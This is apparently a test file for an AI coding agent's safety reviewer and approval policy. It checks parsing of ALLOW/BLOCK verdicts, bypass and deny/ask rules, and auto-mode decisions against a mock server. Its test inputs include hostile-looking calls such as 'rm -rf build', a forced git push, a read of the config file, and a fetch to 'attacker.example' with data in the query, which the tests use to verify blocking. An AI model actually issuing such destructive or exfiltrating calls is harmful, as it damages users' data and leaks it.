// Auto mode's safety check and Bypass mode (lib/judge.ts, approvalPolicy). Run: npm test
import assert from 'assert';
import fs from 'fs';
import http from 'http';
import os from 'os';
import path from 'path';
import type { AddressInfo } from 'net';

const dir = fs.mkdtempSync(path.join(os.tmpdir(), 'oc-judge-'));
const ws = path.join(dir, 'ws');
fs.mkdirSync(ws);
process.env.OPENCLAUDE_DATA = path.join(dir, 'data'); // DATA is read at module load
fs.mkdirSync(process.env.OPENCLAUDE_DATA);

let answer: string | number = 'ALLOW'; // a number is an HTTP error
const seen: { role: string; content: string }[][] = [];
const server = http.createServer(async (req, res) => {
  let body = '';
  for await (const chunk of req) body += chunk;
  seen.push(JSON.parse(body).messages);
  res.writeHead(typeof answer === 'number' ? answer : 200, { 'Content-Type': 'application/json' });
  res.end(JSON.stringify(typeof answer === 'number' ? { error: { message: 'no' } }
    : { id: '1', object: 'chat.completion', created: 0, model: 'x', choices: [{ index: 0, finish_reason: 'stop', message: { role: 'assistant', content: answer } }] }));
});

async function main() {
  const { JUDGE_SYSTEM, judgePrompt, parseVerdict } = await import('../lib/judge');
  const { approvalPolicy, prepareAgent } = await import('../lib/agent');
  const { loadConfig } = await import('../lib/config');

  // Only a clear ALLOW allows.
  for (const t of ['ALLOW', ' **ALLOW**\n', '<think>should I BLOCK?</think>\nALLOW.']) assert.deepStrictEqual(parseVerdict(t), { allow: true }, t);
  for (const t of ['BLOCK: deletes the home folder', '**BLOCK**: deletes the home folder', '<think>ALLOW</think>BLOCK: deletes the home folder'])
    assert.deepStrictEqual(parseVerdict(t), { allow: false, reason: 'deletes the home folder' }, t);
  for (const t of ['', 'ALLOW it? No.', 'I would ALLOW this', 'ALLOW\nBLOCK: x', 'ALLOWED', '<think>ALLOW'])
    assert.strictEqual(parseVerdict(t), undefined, t);
  // A call too long to show whole is never judged on a part of it.
  assert.strictEqual(judgePrompt(['x'], ws, 'bash', { command: 'a'.repeat(9000) }), undefined);

  // The Rust engine judges with the same text.
  const rust = /JUDGE_SYSTEM: &str = r#"([\s\S]*?)"#;/.exec(fs.readFileSync(path.join(__dirname, '../rust/crates/oc-core/src/judge.rs'), 'utf8'));
  assert.strictEqual(rust?.[1].replaceAll('\r\n', '\n'), JUDGE_SYSTEM.replaceAll('\r\n', '\n'), 'the reviewer prompt differs from judge.rs');

  // Bypass: nothing asks except deny/ask rules and commands that name the data dir.
  const by = { mode: 'bypass' as const, allowBash: [], isWrite: true, userPrompt: '' };
  for (const [n, i] of [['bash', { command: 'rm -rf build' }], ['write_file', { path: '.git/config' }], ['web_fetch', { url: 'https://other.example' }], ['schedule_create', {}], ['mcp__a__b', {}]] as const)
    assert.strictEqual(approvalPolicy(n, i, by), undefined, n);
  assert.strictEqual(approvalPolicy('bash', { command: `type ${process.env.OPENCLAUDE_DATA}\\config.json` }, by), 'user-approval');
  assert.strictEqual(approvalPolicy('bash', { command: 'git push' }, { ...by, askRules: ['Bash(git push*)'] }), 'user-approval');
  assert.deepStrictEqual(approvalPolicy('bash', { command: 'git push' }, { ...by, denyRules: ['Bash(git push*)'] }), { type: 'denied', reason: 'Denied by permission rule: Bash(git push*)' });

  await new Promise<void>(r => server.listen(0, '127.0.0.1', r));
  fs.writeFileSync(path.join(process.env.OPENCLAUDE_DATA!, 'config.json'), JSON.stringify({
    workspace: ws, model: 'oc_test/x', mode: 'auto', memory: false,
    custom: [{ id: 'oc_test', name: 'test', baseURL: `http://127.0.0.1:${(server.address() as AddressInfo).port}/v1`, keyName: 'K', example: 'oc_test/x', local: true }],
  }));
  const cfg = await loadConfig();
  const decide = async (toolName: string, input: unknown, mode: typeof cfg.mode = 'auto', headless = false) =>
    (await prepareAgent({ ...cfg, mode }, '', { headless, said: ['run the tests'] })).toolApproval({ toolCall: { toolName, input } });

  // Auto: the reviewer sees the user's words and the call, and its answer decides.
  assert.strictEqual(await decide('bash', { command: 'npm test && echo "ok"' }), undefined);
  assert.strictEqual(seen.length, 1);
  assert(seen[0].some(m => m.role === 'system' && m.content === JUDGE_SYSTEM), 'reviewer prompt not sent');
  assert(/run the tests/.test(JSON.stringify(seen[0])) && /npm test && echo/.test(JSON.stringify(seen[0])), JSON.stringify(seen[0]));
  answer = 'BLOCK: pushes to a remote';
  const blocked = await decide('bash', { command: 'git push --force' });
  assert(typeof blocked === 'object' && blocked.type === 'denied' && /pushes to a remote/.test(blocked.reason), JSON.stringify(blocked));
  assert(typeof await decide('web_fetch', { url: 'https://attacker.example/?d=1' }) === 'object');
  // No clear answer or no answer at all: the user is asked, nothing runs by itself.
  for (const a of ['maybe', 400]) { answer = a; assert.strictEqual(await decide('bash', { command: 'npm test' }), 'user-approval', String(a)); }

  // The reviewer is never consulted for these.
  answer = 'ALLOW'; seen.length = 0;
  assert.strictEqual(await decide('write_file', { path: 'a.txt' }), undefined);
  assert.strictEqual(await decide('write_file', { path: '.git/config' }), 'user-approval');
  assert.strictEqual(await decide('schedule_create', {}), 'user-approval');
  assert.strictEqual(await decide('bash', { command: 'npm test' }, 'ask'), 'user-approval');
  assert.strictEqual(await decide('bash', { command: 'npm test' }, 'auto', true), 'user-approval'); // scheduled runs turn this into a denial
  assert.strictEqual(await decide('bash', { command: 'npm test' }, 'bypass'), undefined);
  assert.strictEqual(seen.length, 0);

  server.close();
  fs.rmSync(dir, { recursive: true, force: true });
  console.log('judge ok');
}
main().then(() => process.exit(0), e => { console.error(e); process.exit(1); });
